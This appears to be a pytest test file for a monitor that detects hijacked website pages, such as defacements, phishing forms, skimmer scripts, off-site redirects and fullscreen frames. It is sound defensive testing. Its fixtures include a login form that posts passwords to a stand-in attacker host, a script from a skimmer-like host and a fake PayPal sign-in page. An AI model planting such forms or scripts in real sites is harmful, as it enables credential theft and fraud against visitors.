"""Tests for the site content watch's signals, one look after another at the fake test site, with
no database: a clean page stays quiet across the changes a normal site makes, and each shape of a
hijacked page is caught (a form that sends passwords elsewhere, a new login or card form, a script
from a new host, a replaced page, a redirect to another site, "hacked by", another brand's sign-in
page, a full-size frame, a meta refresh). Also what a look keeps: hashes, hosts and the title,
never the page's text.

Uses: worker.jobs.site_watch (compare, findings, page, read), tests.site_watch_helpers, the fake
test site. Used by: pytest.
"""

import json

import pytest

from app.models import AppPage
from core.findings import Severity
from tests.site.server import FakeSite
from tests.site_watch_helpers import (
    EVIL,
    LOGIN_FORM,
    PRODUCTS,
    Watcher,
    replaced_page,
    shop_page,
    watched_app,
)
from worker.jobs.site_watch import findings as say
from worker.jobs.site_watch.compare import (
    LAYOUT_IN_COMMON_MAX,
    TEXT_IN_COMMON_MAX,
    accept,
    same_site,
)
from worker.jobs.site_watch.page import SKETCH, read_page, similarity
from worker.jobs.site_watch.read import PAGES, look_at, watched_pages

EVIL_FORM = (
    f'<form action="https://{EVIL}/collect" method="post"><input name="user">'
    '<input type="password" name="pass"></form>'
)
CARD_FORM = (
    '<form action="/pay" method="post"><input name="cardnumber" autocomplete="cc-number">'
    '<input name="cvc"></form>'
)


@pytest.fixture
def shop(good_app: FakeSite, allow_local: None) -> FakeSite:
    """The fake site with the shop's page as its home page."""
    good_app.changes["home_html"] = shop_page()
    return good_app


def _page(url: str) -> AppPage:
    return AppPage(url=url, label="")


def watching(site: FakeSite) -> Watcher:
    """A watcher whose first look, the baseline, is done and was quiet."""
    watcher = Watcher(site)
    assert watcher.look() == []
    return watcher


# --- quiet ---------------------------------------------------------------------------------------


def test_the_first_look_is_quiet_and_an_unchanged_page_stays_quiet(shop: FakeSite) -> None:
    watcher = watching(shop)
    assert watcher.look() == [] and watcher.look() == []


def test_a_page_already_odd_at_the_first_look_is_its_baseline(shop: FakeSite) -> None:
    tag = '<script src="//cdn.other.example/a.js"></script>'
    shop.changes["home_html"] = shop_page(body=EVIL_FORM, head=tag)
    watcher = watching(shop)
    assert watcher.look() == []


def test_small_content_changes_stay_quiet(shop: FakeSite) -> None:
    watcher = watching(shop)
    edits = [
        shop_page(products=[*PRODUCTS[1:], "Brass bottle opener in the shape of a fish"]),
        shop_page(products=[p.replace("grey", "sand") for p in PRODUCTS][:6]),
        shop_page(body="<p>Closed on Monday for stocktaking. Orders ship on Tuesday.</p>"),
        shop_page("Fake shop: winter sale", products=PRODUCTS[:5]),  # a new title, the same page
    ]
    for page in edits:
        shop.changes["home_html"] = page
        assert watcher.look() == []


def test_all_new_text_under_the_same_title_stays_quiet(shop: FakeSite) -> None:
    watcher = watching(shop)
    fresh = [f"Item {n} of the spring range, a different thing entirely, new" for n in range(8)]
    shop.changes["home_html"] = shop_page(products=fresh)
    assert watcher.look() == []


def test_the_baseline_follows_the_page_from_look_to_look(shop: FakeSite) -> None:
    """Ten looks, a product swapped each time: the last page shares little with the first, but
    each look compares with the one before, so none of them is a replaced page."""
    watcher = watching(shop)
    products = list(PRODUCTS)
    for n in range(10):
        products = [*products[1:], f"Hand made thing number {n}, one of a kind, just in today"]
        shop.changes["home_html"] = shop_page(f"Fake shop, week {n}", products)
        assert watcher.look() == []


def test_a_page_that_gives_no_answer_is_skipped(shop: FakeSite) -> None:
    watcher = watching(shop)
    before = json.dumps(watcher.baselines, sort_keys=True)
    for answer in ({"status": 503}, {"status": 404, "home_html": replaced_page()}):
        shop.changes.update({"status": None, **answer})
        assert watcher.look() == []
        look = look_at(watcher.app)
        assert look.read == [] and look.unread == [f"{shop.url}/"]
    shop.changes["challenge"] = "cloudflare"  # a firewall's block page isn't the site's page
    assert watcher.look() == []
    assert json.dumps(watcher.baselines, sort_keys=True) == before


# --- 1. forms ------------------------------------------------------------------------------------


def test_a_new_form_that_sends_passwords_to_another_site_is_critical(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(body=EVIL_FORM)
    (found,) = watcher.look()
    assert found.check_id == say.OFFSITE_FORM and found.severity == Severity.critical
    assert found.location == f"{shop.url}/#posts-to={EVIL}"
    assert found.evidence == {"page": f"{shop.url}/", "posts_to": EVIL, "asks_for": "password"}
    assert "looks like" in found.summary
    assert watcher.ids() == [say.OFFSITE_FORM]  # still there at the next look


def test_a_new_card_form_on_the_apps_own_address_is_medium(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(body=CARD_FORM)
    (found,) = watcher.look()
    assert found.check_id == say.NEW_FORM and found.severity == Severity.medium
    assert found.evidence["asks_for"] == "card"


def test_a_login_form_the_app_already_had_is_not_new(shop: FakeSite) -> None:
    shop.changes["home_html"] = shop_page(body=LOGIN_FORM)
    shop.changes["pages"] = {"/account": shop_page("Your account")}
    watcher = Watcher(shop)
    watcher.app.pages.append(_page(f"{shop.url}/account"))
    assert watcher.look() == []
    # The same kind of form shows up on another watched page: the app had one, so it is quiet.
    shop.changes["pages"] = {"/account": shop_page("Your account", body=LOGIN_FORM)}
    assert watcher.look() == []
    # Sent to another site, it is not.
    shop.changes["pages"] = {"/account": shop_page("Your account", body=EVIL_FORM)}
    assert watcher.ids() == [say.OFFSITE_FORM]


def test_a_password_field_outside_any_form_counts(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(body='<input type="password" id="p">')
    assert watcher.ids() == [say.NEW_FORM]


# --- 2. scripts ----------------------------------------------------------------------------------


def test_a_script_from_a_host_never_seen_is_one_finding_for_the_host(shop: FakeSite) -> None:
    shop.changes["pages"] = {"/shop": shop_page("Shop")}
    watcher = Watcher(shop)
    watcher.app.pages.append(_page(f"{shop.url}/shop"))
    assert watcher.look() == []
    tag = '<script src="https://cdn.skim.example/x.js"></script>'
    shop.changes["home_html"] = shop_page(head=tag)
    shop.changes["pages"] = {"/shop": shop_page("Shop", head=tag)}
    found = watcher.look()
    assert {f.check_id for f in found} == {say.NEW_SCRIPT_HOST}
    assert {f.location for f in found} == {"cdn.skim.example"}  # one issue, whatever the page
    assert found[0].severity == Severity.medium and found[0].evidence["host"] == "cdn.skim.example"


def test_own_scripts_and_hosts_a_scan_recorded_stay_quiet(shop: FakeSite) -> None:
    watcher = watching(shop)
    watcher.scan_hosts = {"js.pay.example"}
    shop.changes["home_html"] = shop_page(
        head='<script src="/static/new-bundle.js"></script>'
        '<script src="https://js.pay.example/v3.js"></script>'
    )
    assert watcher.look() == []


# --- 3. no longer the same site ------------------------------------------------------------------


def test_a_replaced_page_is_caught_and_says_looks_like(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = replaced_page("Account verification")
    (found,) = watcher.look()
    assert found.check_id == say.NOT_SAME_SITE and found.severity == Severity.medium
    assert "no longer looks like" in found.title
    assert found.evidence["title_before"] == "Fake shop"
    assert found.evidence["title_now"] == "Account verification"
    assert found.evidence["text_in_common"] == "0%"
    # The baseline stays where it was, so the finding stays until the page is back.
    assert watcher.ids() == [say.NOT_SAME_SITE]
    shop.changes["home_html"] = shop_page()
    assert watcher.look() == []


def test_the_thresholds_sit_between_an_edit_and_another_page() -> None:
    home = read_page(shop_page().decode(), "https://shop.example/")
    edited = read_page(shop_page(products=PRODUCTS[2:]).decode(), "https://shop.example/")
    other = read_page(replaced_page().decode(), "https://shop.example/")
    assert similarity(home.text, edited.text) > 2 * TEXT_IN_COMMON_MAX
    assert similarity(home.tags, edited.tags) > 2 * LAYOUT_IN_COMMON_MAX
    assert similarity(home.text, other.text) < TEXT_IN_COMMON_MAX / 2
    assert similarity(home.tags, other.tags) < LAYOUT_IN_COMMON_MAX / 2
    assert similarity([], []) == 1.0 and similarity([], home.text) == 0.0


def test_a_page_that_now_redirects_to_another_site_is_caught(shop: FakeSite) -> None:
    with FakeSite("good") as elsewhere:
        target = elsewhere.url.replace("127.0.0.1", "localhost")
        watcher = watching(shop)
        shop.changes["redirects"] = {"/": f"{target}/"}
        (found,) = watcher.look()
        assert found.check_id == say.REDIRECTS_AWAY and found.severity == Severity.medium
        assert found.evidence == {
            "page": f"{shop.url}/",
            "answered_at": "127.0.0.1",
            "now_at": "localhost",
        }
        assert watcher.ids() == [say.REDIRECTS_AWAY]
        shop.changes["redirects"] = {}
        assert watcher.look() == []


def test_a_redirect_inside_the_site_is_quiet(shop: FakeSite) -> None:
    shop.changes["pages"] = {"/start": shop_page()}
    watcher = watching(shop)
    shop.changes["redirects"] = {"/": "/start"}
    assert watcher.look() == []
    assert same_site("www.shop.example", "pay.shop.example")
    assert not same_site("shop.example", "shop.example.evil.test")
    assert not same_site("127.0.0.1", "127.0.0.2") and not same_site("", "")


# --- 4. marks ------------------------------------------------------------------------------------


@pytest.mark.parametrize("title", ["Hacked by n0body", "0wned by the crew", "Site DEFACED BY x"])
def test_hacked_by_at_the_top_is_critical(shop: FakeSite, title: str) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(title)
    (found,) = watcher.look()
    assert found.check_id == say.DEFACED and found.severity == Severity.critical
    assert found.evidence["title"] == title and "looks like" in found.summary


def test_hacked_by_further_down_the_page_is_not_a_mark(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(body="<p>Our old site was hacked by someone in 2019.</p>")
    assert watcher.look() == []


def test_another_brands_sign_in_page_without_the_apps_name_is_critical(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = replaced_page("PayPal: Log in to your account", LOGIN_FORM)
    found = {f.check_id: f for f in watcher.look()}
    assert set(found) == {say.BRAND_LOGIN, say.NOT_SAME_SITE, say.NEW_FORM}
    assert found[say.BRAND_LOGIN].severity == Severity.critical
    assert found[say.BRAND_LOGIN].evidence["names"] == "PayPal"


def test_a_brand_named_on_the_apps_own_page_is_quiet(shop: FakeSite) -> None:
    shop.changes["home_html"] = shop_page(body=LOGIN_FORM)
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page("Pay with PayPal at Fake shop", body=LOGIN_FORM)
    assert watcher.look() == []  # the page still says the app's name
    # An app that is about the brand: its name holds it.
    theirs = Watcher(shop, name="PayPal fee calculator")
    assert theirs.look() == []
    shop.changes["home_html"] = replaced_page("PayPal fees", LOGIN_FORM)
    assert say.BRAND_LOGIN not in theirs.ids()


def test_a_full_size_frame_on_an_empty_page_is_caught(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = (
        b"<html><head><title>Fake shop</title></head><body>"
        b'<iframe src="https://casino.example/" '
        b'style="position:fixed;top:0;left:0;width:100%;height:100%;border:0"></iframe>'
        b"</body></html>"
    )
    (found,) = watcher.look()
    assert found.check_id == say.FRAME and found.evidence["frame_host"] == "casino.example"


def test_a_video_embed_on_a_normal_page_is_quiet(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(
        body='<div class="video"><iframe src="https://video.example/embed/1" '
        'style="position:absolute;width:100%;height:100%"></iframe></div>'
    )
    assert watcher.look() == []


def test_a_meta_refresh_to_another_site_is_caught(shop: FakeSite) -> None:
    watcher = watching(shop)
    shop.changes["home_html"] = shop_page(
        head='<meta http-equiv="refresh" content="0; url=https://pills.example/buy">'
    )
    (found,) = watcher.look()
    assert found.check_id == say.META_REFRESH and found.evidence["sends_to"] == "pills.example"
    shop.changes["home_html"] = shop_page(head='<meta http-equiv="refresh" content="5;url=/new">')
    assert watcher.look() == []


# --- what is kept, and accepting -----------------------------------------------------------------


def test_a_look_keeps_hashes_hosts_and_the_title_never_the_text(shop: FakeSite) -> None:
    shop.changes["home_html"] = shop_page(
        body="<p>Write to jane.doe@example.com or call 0612345678.</p>" + LOGIN_FORM
    )
    watcher = watching(shop)
    (kept,) = watcher.baselines.values()
    assert set(kept) == {"title", "host", "forms", "hosts", "text", "tags", "marks"}
    assert kept["title"] == "Fake shop" and kept["forms"] == ["password|127.0.0.1"]
    assert all(isinstance(n, int) for n in kept["text"] + kept["tags"])
    assert len(kept["text"]) <= SKETCH and len(kept["tags"]) <= SKETCH
    stored = json.dumps(kept)
    assert "jane" not in stored and "0612345678" not in stored and "mug" not in stored


def test_accepting_makes_the_page_as_seen_the_baseline() -> None:
    baseline = {"title": "Shop", "host": "a.example", "forms": ["password|a.example"], "hosts": []}
    seen = {
        "title": "New shop",
        "host": "a.example",
        "forms": ["card|pay.example"],
        "hosts": ["cdn.example"],
        "marks": ["refresh:b.example"],
        "text": [1],
        "tags": [2],
    }
    assert accept(baseline, seen) == {
        **seen,
        "forms": ["card|pay.example", "password|a.example"],
        "marks": ["refresh:b.example"],
    }


# --- which pages ---------------------------------------------------------------------------------


def test_the_home_page_and_the_apps_own_pages_at_most_five(good_app: FakeSite) -> None:
    app = watched_app(good_app)
    paths = ["/", "/shop", "/about#team", "/cart", "/checkout", "/blog", "/more"]
    for url in [*(f"{good_app.url}{p}" for p in paths), "https://other.example/page"]:
        app.pages.append(_page(url))
    pages = watched_pages(app)
    assert len(pages) == PAGES and pages[0] == f"{good_app.url}/"
    assert pages[1:] == [f"{good_app.url}{p}" for p in ("/shop", "/about", "/cart", "/checkout")]
    app.scope_exclude = "/cart"
    assert f"{good_app.url}/cart" not in watched_pages(app)
